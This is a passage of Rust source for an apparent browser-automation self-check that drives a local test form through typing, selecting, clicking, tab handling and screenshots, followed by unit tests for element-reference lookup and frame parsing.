            .unwrap_or_else(|e| e);
        let refs = |role: Option<&str>, name: &str| ref_of(&snap, role, name);
        let (email, who, country, news, help, flavor, notes, send, shadow, next) = (
            refs(Some("textbox"), "Email"),
            refs(Some("textbox"), "Name"),
            refs(Some("combobox"), "Country"),
            refs(Some("checkbox"), "Subscribe to news"),
            refs(Some("button"), "Help"),
            refs(Some("combobox"), "Flavor"),
            refs(Some("textbox"), "Notes"),
            refs(Some("button"), "Send"),
            refs(Some("button"), "Shadow button"),
            refs(Some("link"), "Next page"),
        );
        t.check(
            "the outline names the form's fields with refs",
            [&email, &who, &country, &news, &help, &flavor, &notes, &send]
                .iter()
                .all(|r| r.is_some()),
            snap.clone(),
        );
        t.check(
            "the outline reaches into the shadow root",
            shadow.is_some(),
            "no Shadow button",
        );
        t.check(
            "the outline reaches into the same-origin frame",
            snap.contains("\"Frame link\"") && snap.contains("In the frame"),
            "no Frame link",
        );
        t.check(
            "links show where they go",
            snap.contains("-> /next.html"),
            "no href",
        );
        let r0 = |r: &Option<String>| r.clone().unwrap_or_else(|| "e0".into());

        // Type, as a person would.
        let r = self
            .browser_tool(
                "browser_type",
                "Email",
                json!({"ref": r0(&email), "text": "ada@example.com"}),
            )
            .await?;
        t.check(
            "type an email",
            r.as_ref()
                .is_ok_and(|v| text_of(v).contains("ada@example.com")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_type",
                "Name",
                json!({"ref": r0(&who), "text": "Ada"}),
            )
            .await?;
        t.check(
            "type into a field kept like React's",
            r.is_ok(),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_wait",
                "Hello, Ada",
                json!({"text": "Hello, Ada", "timeout_ms": 3000}),
            )
            .await?;
        t.check(
            "the page's own state saw the typing",
            r.is_ok(),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_select",
                "Country: Norway",
                json!({"ref": r0(&country), "option": "Norway"}),
            )
            .await?;
        t.check(
            "choose in a drop-down",
            r.as_ref().is_ok_and(|v| text_of(v).contains("Norway")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_click",
                "Subscribe to news",
                json!({"ref": r0(&news)}),
            )
            .await?;
        t.check("tick a checkbox", r.is_ok(), format!("{r:?}"));
        let r = self
            .browser_tool(
                "browser_type",
                "Notes",
                json!({"ref": r0(&notes), "text": "Hi there"}),
            )
            .await?;
        t.check(
            "type into an editable area",
            r.as_ref().is_ok_and(|v| text_of(v).contains("Hi there")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool("browser_hover", "Help", json!({"ref": r0(&help)}))
            .await?;
        let tip = self
            .browser_tool(
                "browser_wait",
                "the tooltip",
                json!({"text": "We never share your email", "timeout_ms": 2000}),
            )
            .await?;
        t.check(
            "hover shows a tooltip",
            r.is_ok() && tip.is_ok(),
            format!("{r:?} {tip:?}"),
        );
        let r = self
            .browser_tool(
                "browser_select",
                "Flavor: Mint",
                json!({"ref": r0(&flavor), "option": "Mint"}),
            )
            .await?;
        let picked = self
            .browser_tool(
                "browser_wait",
                "Flavor: Mint",
                json!({"text": "Flavor: Mint", "timeout_ms": 2000}),
            )
            .await?;
        t.check(
            "choose in a list of the page's own",
            r.is_ok() && picked.is_ok(),
            format!("{r:?} {picked:?}"),
        );

        // The page draws a control again (as React does): its ref still reaches it, by its role
        // and name, and the answer says so.
        let (draft, redraw, city) = (
            refs(Some("button"), "Save draft"),
            refs(Some("button"), "Redraw"),
            refs(Some("combobox"), "City"),
        );
        let drew = self
            .browser_tool("browser_click", "Redraw", json!({"ref": r0(&redraw)}))
            .await?;
        let r = self
            .browser_tool("browser_click", "Save draft", json!({"ref": r0(&draft)}))
            .await?;
        let saved = self
            .browser_tool(
                "browser_wait",
                "Draft: saved",
                json!({"text": "Draft: saved", "timeout_ms": 2000}),
            )
            .await?;
        t.check(
            "a ref whose element the page drew again still reaches it",
            drew.is_ok()
                && r.as_ref().is_ok_and(|v| text_of(v).contains("redrawn"))
                && saved.is_ok(),
            format!("{drew:?} {r:?} {saved:?}"),
        );
        // Typing into a combobox goes into the one field inside it.
        let r = self
            .browser_tool(
                "browser_type",
                "City",
                json!({"ref": r0(&city), "text": "Oslo"}),
            )
            .await?;
        let typed = self
            .browser_tool(
                "browser_wait",
                "City: Oslo",
                json!({"text": "City: Oslo", "timeout_ms": 2000}),
            )
            .await?;
        t.check(
            "type into the field inside a combobox",
            r.is_ok() && typed.is_ok(),
            format!("{r:?} {typed:?}"),
        );
        let r = self
            .browser_tool(
                "browser_press",
                "Tab",
                json!({"key": "Shift+Tab", "ref": r0(&email)}),
            )
            .await?;
        t.check("press a key", r.is_ok(), format!("{r:?}"));

        // Send it.
        let r = self
            .browser_tool("browser_click", "Send", json!({"ref": r0(&send)}))
            .await?;
        t.check("click the submit button", r.is_ok(), format!("{r:?}"));
        let want = "Submitted: ada@example.com / Ada / no / subscribed / notes: Hi there";
        let r = self
            .browser_tool(
                "browser_wait",
                "Submitted",
                json!({"text": want, "timeout_ms": 3000}),
            )
            .await?;
        t.check(
            "the form went with everything typed and chosen",
            r.is_ok(),
            format!("{r:?}"),
        );
        let r = self.browser_tool("browser_text", "", json!({})).await?;
        t.check(
            "read the page's text",
            r.as_ref().is_ok_and(|v| text_of(v).contains(want)),
            format!("{r:?}"),
        );

        // The rest of the page.
        let r = self
            .browser_tool(
                "browser_click",
                "Shadow button",
                json!({"ref": r0(&shadow)}),
            )
            .await?;
        let inside = self
            .browser_tool(
                "browser_wait",
                "Shadow clicked",
                json!({"text": "Shadow clicked", "timeout_ms": 2000}),
            )
            .await?;
        t.check(
            "click inside a shadow root",
            r.is_ok() && inside.is_ok(),
            format!("{r:?} {inside:?}"),
        );
        let r = self
            .browser_tool("browser_scroll", "down", json!({"direction": "down"}))
            .await?;
        t.check(
            "scroll down",
            r.as_ref()
                .is_ok_and(|v| !text_of(v).contains("Now 0 px down")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool("browser_screenshot", "", json!({}))
            .await?;
        let shot = r.as_ref().map(|v| v["image"].is_string());
        t.check("take a screenshot", shot == Ok(true), format!("{r:?}"));
        if let Ok(v) = &r {
            text_of(v);
        }
        let r = self
            .browser_tool(
                "browser_screenshot",
                "the whole page",
                json!({"full_page": true}),
            )
            .await?;
        t.check(
            "take a screenshot of the whole page",
            r.as_ref().is_ok_and(|v| text_of(v).contains("whole page")),
            format!("{r:?}"),
        );

        // Away and back.
        let r = self
            .browser_tool("browser_click", "Next page", json!({"ref": r0(&next)}))
            .await?;
        t.check(
            "follow a link",
            r.as_ref().is_ok_and(|v| text_of(v).contains("/next.html")),
            format!("{r:?}"),
        );
        let r = self.browser_tool("browser_back", "", json!({})).await?;
        t.check(
            "go back",
            r.as_ref().is_ok_and(|v| text_of(v).contains("/form.html")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_open",
                "next page in a new tab",
                json!({"url": format!("{base}/next.html"), "new_tab": true}),
            )
            .await?;
        let r2 = self.browser_tool("browser_tabs", "", json!({})).await?;
        let tabs = r2.as_ref().map(text_of).unwrap_or_default();
        t.check(
            "open a second tab",
            r.is_ok() && tabs.contains("Next page") && tabs.contains("Trek browser check"),
            format!("{r:?} {tabs}"),
        );
        let first = tabs
            .lines()
            .find(|l| l.contains("Trek browser check"))
            .and_then(|l| l.trim_start_matches("- tab ").split([' ', ':']).next())
            .and_then(|n| n.parse::<u64>().ok());
        let second = tabs
            .lines()
            .find(|l| l.contains("Next page"))
            .and_then(|l| l.trim_start_matches("- tab ").split([' ', ':']).next())
            .and_then(|n| n.parse::<u64>().ok());
        let r = self
            .browser_tool(
                "browser_switch",
                "the form's tab",
                json!({"tab": first.unwrap_or(0)}),
            )
            .await?;
        t.check(
            "switch tabs",
            r.as_ref().is_ok_and(|v| text_of(v).contains("form.html")),
            format!("{r:?}"),
        );
        let r = self
            .browser_tool(
                "browser_close",
                "the second tab",
                json!({"tab": second.unwrap_or(0)}),
            )
            .await?;
        t.check("close a tab", r.is_ok(), format!("{r:?}"));
        let r = self
            .browser_tool(
                "browser_click",
                "a ref that isn't there",
                json!({"ref": "e99999"}),
            )
            .await?;
        t.check(
            "a stale ref says so",
            r.as_ref().is_err_and(|e| e.contains("snapshot")),
            format!("{r:?}"),
        );

        if approvals {
            let snap = self
                .browser_tool("browser_snapshot", "", json!({"interactive_only": true}))
                .await?
                .map(|v| text_of(&v))
                .unwrap_or_default();
            let pw = ref_of(&snap, Some("textbox"), "Password");
            let r = self
                .browser_tool(
                    "browser_type",
                    "Password",
                    json!({"ref": r0(&pw), "text": "hunter2"}),
                )
                .await?;
            t.check(
                "type a password (asks below full access)",
                r.is_ok(),
                format!("{r:?}"),
            );
            let r = self
                .browser_tool(
                    "browser_eval",
                    "document.title",
                    json!({"js": "document.title"}),
                )
                .await?;
            t.check(
                "run a script (asks below full access)",
                r.as_ref()
                    .is_ok_and(|v| text_of(v).contains("Trek browser check")),
                format!("{r:?}"),
            );
        }
        self.pause(Duration::from_millis(200)).await?;
        self.say(&t.report()).await
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn refs_are_found_by_role_and_name() {
        let outline = "- form \"Sign up\":\n  - textbox \"Email\" [ref=e1] [required]\n  - textbox \"Name\" [ref=e2]\n  - button \"Send\" [ref=e9]\n- link \"Send feedback\" [ref=e10] -> /f";
        assert_eq!(
            ref_of(outline, Some("textbox"), "Name").as_deref(),
            Some("e2")
        );
        assert_eq!(
            ref_of(outline, Some("button"), "Send").as_deref(),
            Some("e9")
        );
        assert_eq!(ref_of(outline, Some("link"), "Send"), None);
        assert_eq!(ref_of(outline, None, "Email").as_deref(), Some("e1"));
    }

    #[test]
    fn the_test_site_serves_its_pages() {
        assert!(page("/form.html").unwrap().contains("<trek-card>"));
        assert!(page("/").unwrap().contains("Sign up"));
        assert!(page("/next.html").unwrap().contains("Next page"));
        assert!(page("/frame.html").unwrap().contains("Frame link"));
        assert!(page("/nope").is_none());
        // A frame's part of an outline is what's under its line.
        let outline = "- iframe \"Sign in\" [ref=e3] [frame from http://127.0.0.1:2]:\n  - textbox \"Email\" [ref=f1e1]\n  - button \"Continue\" [ref=f1e3]\n- iframe \"Sign in\" [ref=e4] [frame from http://localhost:2]:\n  - textbox \"Email\" [ref=f2e1]\n- link \"Help\" [ref=e5]";
        let part = frame_part(outline, "http://localhost:2");
        assert_eq!(
            ref_of(&part, Some("textbox"), "Email").as_deref(),
            Some("f2e1")
        );
        let part = frame_part(outline, "http://127.0.0.1:2");
        assert_eq!(
            ref_of(&part, Some("textbox"), "Email").as_deref(),
            Some("f1e1")
        );
        assert!(part.contains("Continue") && !part.contains("Help"));
        assert_eq!(frame_part(outline, "http://nowhere.example"), "");
        let mut t = Tally::default();
        t.check("a", true, "");
        t.check("b", false, "because");
        assert!(
            t.report()
                .starts_with("Browser check: 1 of 2 steps failed.")
        );
        assert!(t.report().contains("- ✗ b: because"));
    }
}
